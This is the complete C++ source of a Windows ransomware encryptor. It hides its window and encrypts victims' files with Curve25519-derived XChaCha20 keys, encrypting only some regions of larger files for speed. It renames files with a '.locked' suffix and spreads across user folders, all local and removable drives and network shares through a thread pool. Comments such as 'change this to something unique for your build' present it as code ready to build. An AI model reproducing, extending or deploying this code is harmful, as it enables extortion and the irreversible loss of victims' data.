#pragma comment(linker, "/SUBSYSTEM:WINDOWS")
#pragma comment(linker, "/ENTRY:wWinMainCRTStartup")

#include <windows.h>
#include <wincrypt.h>
#include <shlwapi.h>

#include "hash/hkdf.h"
#include "crypto/poly1305.h"
#include "crypto/curve25519-donna.h"
#include "crypto/xchacha20.h"
#include "threadpool.h"
#include "hash/Crc32.h"

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shlwapi.lib")

const uint8_t basepoint[32] = { 9 };
const DWORD BufferSize = 1048576;

const uint32_t CRYPTO_VERSION = 0x00020001; // v2.1 (XChaCha20)

#define ENABLE_NETWORK_SCAN 1   
#define THREAD_COUNT 0  // 0 = auto-detect (CPU cores * 2)

// Unique mutex name - change this to something unique for your build
#define MUTEX_NAME L"Global\\{E7A3F9C2-4B1D-4E8F-9A2C-6D5E8F1B3C4A}"

// Placeholder must be exactly 32 bytes
uint8_t master_public[32] = {
    'c',  'u',  'r',  'v',  'p',  'a',  't',  't',  'e',  'r',
    'n',  0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00
};

#pragma pack(push, 1)
struct FileMetadata {
    uint32_t version;
    uint8_t ephemeral_public[32];
    uint8_t nonce[24];              // XChaCha20 uses 24-byte nonce
    uint8_t encryption_mode;
    uint64_t original_size;
    uint8_t poly1305_tag[16];
    uint32_t metadata_checksum;
};
#pragma pack(pop)

enum EncryptionMode {
    MODE_FULL = 1,
    MODE_HEADER = 2,
    MODE_PARTIAL_50 = 3,
    MODE_PARTIAL_20 = 4
};

struct EncryptionRegion {
    LONGLONG start;
    LONGLONG size;
};

const wchar_t* targetExtensions[] = {
    L".abc"
};

const wchar_t* skipDirs[] = {
    L"Windows",
    L"Program Files",
    L"Program Files (x86)",
    L"ProgramData",
    L"$Recycle.Bin",
    L"System Volume Information"
};

BOOL ShouldEncryptFile(const wchar_t* filename) {
    const wchar_t* ext = PathFindExtensionW(filename);
    if (!ext || !*ext) return FALSE;

    for (size_t i = 0; i < sizeof(targetExtensions) / sizeof(targetExtensions[0]); i++) {
        if (_wcsicmp(ext, targetExtensions[i]) == 0) {
            return TRUE;
        }
    }
    return FALSE;
}

BOOL ShouldSkipDirectory(const wchar_t* dirname) {
    for (size_t i = 0; i < sizeof(skipDirs) / sizeof(skipDirs[0]); i++) {
        if (_wcsicmp(dirname, skipDirs[i]) == 0) {
            return TRUE;
        }
    }
    return FALSE;
}

BOOL WriteFullData(HANDLE hFile, LPBYTE Buffer, DWORD Size) {
    DWORD bytesWritten = 0;
    DWORD totalWritten = 0;
    while (totalWritten < Size) {
        if (!WriteFile(hFile, Buffer + totalWritten, Size - totalWritten, &bytesWritten, NULL) || bytesWritten == 0) {
            return FALSE;
        }
        totalWritten += bytesWritten;
    }
    return TRUE;
}

BOOL ReadFullData(HANDLE hFile, LPBYTE Buffer, DWORD Size) {
    DWORD bytesRead = 0;
    DWORD totalRead = 0;
    while (totalRead < Size) {
        if (!ReadFile(hFile, Buffer + totalRead, Size - totalRead, &bytesRead, NULL) || bytesRead == 0) {
            return FALSE;
        }
        totalRead += bytesRead;
    }
    return TRUE;
}

BOOL CalculateRegions(LONGLONG fileSize, EncryptionMode mode, EncryptionRegion* regions, int* regionCount) {
    *regionCount = 0;

    switch (mode) {
    case MODE_FULL:
        regions[0].start = 0;
        regions[0].size = fileSize;
        *regionCount = 1;
        return TRUE;

    case MODE_HEADER:
        regions[0].start = 0;
        regions[0].size = min(1048576LL, fileSize);
        *regionCount = 1;
        return TRUE;

    case MODE_PARTIAL_50: {
        LONGLONG partSize = (fileSize * 10) / 100;
        LONGLONG stepSize = partSize;
        if (partSize == 0) return FALSE;
        for (int i = 0; i < 5; i++) {
            LONGLONG start = i * (partSize + stepSize);
            if (start >= fileSize) break;
            regions[i].start = start;
            regions[i].size = min(partSize, fileSize - start);
            (*regionCount)++;
        }
        return (*regionCount > 0);
    }

    case MODE_PARTIAL_20: {
        LONGLONG partSize = (fileSize * 10) / 100;
        if (partSize == 0) return FALSE;
        LONGLONG totalParts = partSize * 3;
        if (totalParts >= fileSize) {
            regions[0].start = 0;
            regions[0].size = fileSize;
            *regionCount = 1;
            return TRUE;
        }
        LONGLONG stepSize = (fileSize - totalParts) / 2;
        for (int i = 0; i < 3; i++) {
            LONGLONG start = (i == 0) ? 0 : (partSize + stepSize) * i;
            if (start >= fileSize) break;
            regions[i].start = start;
            regions[i].size = min(partSize, fileSize - start);
            (*regionCount)++;
        }
        return (*regionCount > 0);
    }

    default:
        return FALSE;
    }
}

BOOL EncryptRegion(HANDLE hFile, LPBYTE Buffer, XChaCha_ctx* ctx,
    LONGLONG startPos, LONGLONG regionSize) {

    if (regionSize <= 0) return FALSE;

    LARGE_INTEGER offset;
    offset.QuadPart = startPos;
    if (!SetFilePointerEx(hFile, offset, NULL, FILE_BEGIN)) {
        return FALSE;
    }

    LONGLONG totalProcessed = 0;
    while (totalProcessed < regionSize) {
        DWORD chunkSize = (regionSize - totalProcessed > BufferSize) ?
            BufferSize : (DWORD)(regionSize - totalProcessed);

        if (!ReadFullData(hFile, Buffer, chunkSize)) {
            return FALSE;
        }

        xchacha_encrypt_bytes(ctx, Buffer, Buffer, chunkSize);

        offset.QuadPart = startPos + totalProcessed;
        if (!SetFilePointerEx(hFile, offset, NULL, FILE_BEGIN)) {
            return FALSE;
        }

        if (!WriteFullData(hFile, Buffer, chunkSize)) {
            return FALSE;
        }

        totalProcessed += chunkSize;
    }

    return TRUE;
}

BOOL EncryptFileRegions(HANDLE hFile, LPBYTE Buffer, uint8_t* key, uint8_t* nonce,
    EncryptionRegion* regions, int regionCount) {

    XChaCha_ctx ctx;
    xchacha_keysetup(&ctx, key, nonce);

    for (int i = 0; i < regionCount; i++) {
        if (!EncryptRegion(hFile, Buffer, &ctx, regions[i].start, regions[i].size)) {
            SecureZeroMemory(&ctx, sizeof(ctx));
            return FALSE;
        }
    }

    SecureZeroMemory(&ctx, sizeof(ctx));
    return TRUE;
}

BOOL ComputePoly1305MAC(HANDLE hFile, LONGLONG fileSize, uint8_t* poly_key, uint8_t* tag) {
    poly1305_context ctx;
    poly1305_init(&ctx, poly_key);

    LPBYTE buffer = (LPBYTE)malloc(BufferSize);
    if (!buffer) return FALSE;

    LARGE_INTEGER offset;
    offset.QuadPart = 0;
    SetFilePointerEx(hFile, offset, NULL, FILE_BEGIN);

    LONGLONG remaining = fileSize;
    while (remaining > 0) {
        DWORD toRead = (remaining > BufferSize) ? BufferSize : (DWORD)remaining;
        if (!ReadFullData(hFile, buffer, toRead)) {
            free(buffer);
            return FALSE;
        }
        poly1305_update(&ctx, buffer, toRead);
        remaining -= toRead;
    }

    poly1305_finish(&ctx, tag);
    free(buffer);
    return TRUE;
}

bool encryptFile(const wchar_t* filepath, HCRYPTPROV hProv) {
    uint8_t ephemeral_private[32] = { 0 };
    uint8_t ephemeral_public[32] = { 0 };
    uint8_t shared_secret[32] = { 0 };

    if (!CryptGenRandom(hProv, 32, ephemeral_private)) {
        return false;
    }

    curve25519_donna(ephemeral_public, ephemeral_private, basepoint);
    curve25519_donna(shared_secret, ephemeral_private, master_public);

    uint8_t xchacha_key[32] = { 0 };
    uint8_t poly_key[32] = { 0 };
    uint8_t nonce[24] = { 0 };

    uint8_t okm[64];
    HKDF_SHA512((const uint8_t*)"filecrypto-v2.1", 15,
        shared_secret, 32,
        (const uint8_t*)"key-derivation", 14,
        okm, 64);
    memcpy(xchacha_key, okm, 32);
    memcpy(poly_key, okm + 32, 32);
    SecureZeroMemory(okm, 64);

    if (!CryptGenRandom(hProv, 24, nonce)) {
        SecureZeroMemory(ephemeral_private, 32);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        return false;
    }

    HANDLE hFile = CreateFileW(filepath, GENERIC_READ | GENERIC_WRITE,
        0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);

    if (hFile == INVALID_HANDLE_VALUE) {
        SecureZeroMemory(ephemeral_private, 32);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        return false;
    }

    LARGE_INTEGER fileSize;
    if (!GetFileSizeEx(hFile, &fileSize)) {
        CloseHandle(hFile);
        SecureZeroMemory(ephemeral_private, 32);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        return false;
    }

    LPBYTE buffer = (LPBYTE)malloc(BufferSize);
    if (!buffer) {
        CloseHandle(hFile);
        SecureZeroMemory(ephemeral_private, 32);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        return false;
    }

    EncryptionMode mode;
    if (fileSize.QuadPart <= 1048576) mode = MODE_FULL;
    else if (fileSize.QuadPart <= 5242880) mode = MODE_HEADER;
    else if (fileSize.QuadPart <= 52428800) mode = MODE_PARTIAL_50;
    else mode = MODE_PARTIAL_20;

    EncryptionRegion regions[10];
    int regionCount = 0;

    if (!CalculateRegions(fileSize.QuadPart, mode, regions, &regionCount) || regionCount == 0) {
        free(buffer);
        CloseHandle(hFile);
        SecureZeroMemory(ephemeral_private, 32);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        return false;
    }

    BOOL success = EncryptFileRegions(hFile, buffer, xchacha_key, nonce, regions, regionCount);

    if (!success) {
        free(buffer);
        CloseHandle(hFile);
        SecureZeroMemory(ephemeral_private, 32);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        SecureZeroMemory(nonce, 24);
        return false;
    }

    FileMetadata meta = { 0 };
    if (!ComputePoly1305MAC(hFile, fileSize.QuadPart, poly_key, meta.poly1305_tag)) {
        free(buffer);
        CloseHandle(hFile);
        SecureZeroMemory(ephemeral_private, 32);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        SecureZeroMemory(nonce, 24);
        return false;
    }

    meta.version = CRYPTO_VERSION;
    memcpy(meta.ephemeral_public, ephemeral_public, 32);
    memcpy(meta.nonce, nonce, 24);
    meta.encryption_mode = (uint8_t)mode;
    meta.original_size = (uint64_t)fileSize.QuadPart;

    // Calculate proper CRC32 checksum over metadata (excluding the checksum field itself)
    meta.metadata_checksum = crc32_fast(&meta, sizeof(FileMetadata) - sizeof(uint32_t), 0);

    LARGE_INTEGER endPos;
    endPos.QuadPart = 0;
    if (!SetFilePointerEx(hFile, endPos, NULL, FILE_END)) {
        free(buffer);
        CloseHandle(hFile);
        SecureZeroMemory(ephemeral_private, 32);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        SecureZeroMemory(nonce, 24);
        return false;
    }

    DWORD bytesWritten = 0;
    if (!WriteFile(hFile, &meta, sizeof(meta), &bytesWritten, NULL) || bytesWritten != sizeof(meta)) {
        free(buffer);
        CloseHandle(hFile);
        SecureZeroMemory(ephemeral_private, 32);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        SecureZeroMemory(nonce, 24);
        return false;
    }

    CloseHandle(hFile);

    wchar_t newPath[MAX_PATH];
    wcscpy_s(newPath, MAX_PATH, filepath);
    wcscat_s(newPath, MAX_PATH, L".locked");

    if (!MoveFileW(filepath, newPath)) {
        free(buffer);
        SecureZeroMemory(ephemeral_private, 32);
        SecureZeroMemory(shared_secret, 32);
        SecureZeroMemory(xchacha_key, 32);
        SecureZeroMemory(poly_key, 32);
        SecureZeroMemory(nonce, 24);
        return false;
    }

    SecureZeroMemory(ephemeral_private, 32);
    SecureZeroMemory(shared_secret, 32);
    SecureZeroMemory(xchacha_key, 32);
    SecureZeroMemory(poly_key, 32);
    SecureZeroMemory(nonce, 24);

    free(buffer);
    return true;
}

// Thread pool for encryption
class EncryptionThreadPool : public ThreadPool {
protected:
    void ProcessFile(const wchar_t* filepath) override {
        HCRYPTPROV hProv = (HCRYPTPROV)GetContext();
        encryptFile(filepath, hProv);
    }

public:
    EncryptionThreadPool(DWORD numThreads, HCRYPTPROV hProv)
        : ThreadPool(numThreads, (void*)hProv) {
    }
};

// Global pointer for netscan compatibility
static EncryptionThreadPool* g_encryptionPool = NULL;

// Forward declarations
void ProcessDirectoryThreaded(const wchar_t* path, EncryptionThreadPool* pool);

// Wrapper function for netscan compatibility - matches netscan.cpp signature
void ProcessDirectory(const wchar_t* path, HCRYPTPROV hProv) {
    if (g_encryptionPool) {
        ProcessDirectoryThreaded(path, g_encryptionPool);
    }
}

void ProcessDirectoryThreaded(const wchar_t* path, EncryptionThreadPool* pool) {
    wchar_t searchPath[MAX_PATH];
    if (wcslen(path) + 3 >= MAX_PATH) return;

    wcscpy_s(searchPath, MAX_PATH, path);
    wcscat_s(searchPath, MAX_PATH, L"\\*");

    WIN32_FIND_DATAW findData;
    HANDLE hFind = FindFirstFileW(searchPath, &findData);

    if (hFind == INVALID_HANDLE_VALUE) return;

    do {
        if (wcscmp(findData.cFileName, L".") == 0 || wcscmp(findData.cFileName, L"..") == 0) {
            continue;
        }

        wchar_t fullPath[MAX_PATH];
        if (wcslen(path) + wcslen(findData.cFileName) + 2 >= MAX_PATH) {
            continue;
        }

        wcscpy_s(fullPath, MAX_PATH, path);
        wcscat_s(fullPath, MAX_PATH, L"\\");
        wcscat_s(fullPath, MAX_PATH, findData.cFileName);

        if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            if (!ShouldSkipDirectory(findData.cFileName)) {
                ProcessDirectoryThreaded(fullPath, pool);
            }
        }
        else {
            if (!(findData.dwFileAttributes & (FILE_ATTRIBUTE_SYSTEM | FILE_ATTRIBUTE_READONLY))) {
                if (ShouldEncryptFile(findData.cFileName)) {
                    pool->AddWork(fullPath);
                }
            }
        }
    } while (FindNextFileW(hFind, &findData));

    FindClose(hFind);
}

// Netscan module
#if ENABLE_NETWORK_SCAN
#include "netscan.h"
#endif

int WINAPI wWinMain(_In_ HINSTANCE hInstance,
    _In_opt_ HINSTANCE hPrevInstance,
    _In_ LPWSTR lpCmdLine,
    _In_ int nShowCmd
) {
    // ========== SINGLE INSTANCE CHECK ==========
    HANDLE hMutex = CreateMutexW(NULL, TRUE, MUTEX_NAME);
    if (GetLastError() == ERROR_ALREADY_EXISTS) {
        // Another instance is already running - exit immediately
        if (hMutex) CloseHandle(hMutex);
        return 0;
    }
    // ===========================================

    HCRYPTPROV hProv;
    if (!CryptAcquireContext(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) {
        if (hMutex) CloseHandle(hMutex);
        return 1;
    }

    // Create thread pool
    EncryptionThreadPool* pool = new EncryptionThreadPool(THREAD_COUNT, hProv);
    g_encryptionPool = pool; // Set global for netscan compatibility

    // Local encryption
    wchar_t userProfile[MAX_PATH];
    if (GetEnvironmentVariableW(L"USERPROFILE", userProfile, MAX_PATH)) {
        wchar_t desktop[MAX_PATH];
        wchar_t documents[MAX_PATH];
        wchar_t pictures[MAX_PATH];

        wcscpy_s(desktop, MAX_PATH, userProfile);
        wcscat_s(desktop, MAX_PATH, L"\\Desktop");
        ProcessDirectoryThreaded(desktop, pool);

        wcscpy_s(documents, MAX_PATH, userProfile);
        wcscat_s(documents, MAX_PATH, L"\\Documents");
        ProcessDirectoryThreaded(documents, pool);

        wcscpy_s(pictures, MAX_PATH, userProfile);
        wcscat_s(pictures, MAX_PATH, L"\\Pictures");
        ProcessDirectoryThreaded(pictures, pool);
    }

    DWORD drivesMask = GetLogicalDrives();
    for (DWORD i = 0; i < 26; i++) {
        if (drivesMask & (1 << i)) {
            wchar_t drivePath[4] = { (wchar_t)(L'A' + i), L':', L'\\', L'\0' };
            UINT driveType = GetDriveTypeW(drivePath);

            if (driveType == DRIVE_FIXED || driveType == DRIVE_REMOVABLE) {
                ProcessDirectoryThreaded(drivePath, pool);
            }
        }
    }

#if ENABLE_NETWORK_SCAN
    // Netscan will call ProcessDirectory(path, hProv) which uses global pool
    NetScan::ProcessConnectedNetworkDrives(hProv);
#endif

    // Wait for all encryption tasks to complete
    g_encryptionPool = NULL;
    delete pool;

    CryptReleaseContext(hProv, 0);

    // Release mutex before exit
    if (hMutex) {
        ReleaseMutex(hMutex);
        CloseHandle(hMutex);
    }

    return 0;
}